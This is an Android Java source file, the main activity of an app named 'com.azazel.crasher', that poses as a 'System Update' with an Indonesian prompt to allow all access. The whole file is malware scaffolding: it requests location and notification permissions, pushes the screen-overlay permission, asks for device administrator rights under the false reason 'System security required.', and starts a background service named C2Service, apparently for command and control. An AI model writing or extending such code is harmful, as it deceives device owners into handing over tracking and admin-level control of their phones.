package com.azazel.crasher;

import android.app.Activity;
import android.app.admin.DevicePolicyManager;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.net.Uri;
import android.os.Bundle;
import android.provider.Settings;
import android.view.Gravity;
import android.widget.TextView;

public class MainActivity extends Activity {
    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        TextView tv = new TextView(this);
        tv.setText("System Update\n\nSilakan izinkan semua akses untuk melanjutkan pembaruan sistem.");
        tv.setGravity(Gravity.CENTER);
        tv.setTextSize(18);
        setContentView(tv);

        requestPermissions(new String[]{
            android.Manifest.permission.ACCESS_FINE_LOCATION,
            android.Manifest.permission.ACCESS_COARSE_LOCATION,
            android.Manifest.permission.POST_NOTIFICATIONS
        }, 1);

        if (!Settings.canDrawOverlays(this)) {
            startActivity(new Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION, Uri.parse("package:" + getPackageName())));
        }

        DevicePolicyManager dpm = (DevicePolicyManager) getSystemService(Context.DEVICE_POLICY_SERVICE);
        ComponentName admin = new ComponentName(this, MyDeviceAdmin.class);
        if (!dpm.isAdminActive(admin)) {
            Intent i = new Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN);
            i.putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, admin);
            i.putExtra(DevicePolicyManager.EXTRA_ADD_EXPLANATION, "System security required.");
            startActivity(i);
        }

        if (android.os.Build.VERSION.SDK_INT >= 26) {
            startForegroundService(new Intent(this, C2Service.class));
        } else {
            startService(new Intent(this, C2Service.class));
        }
    }
}
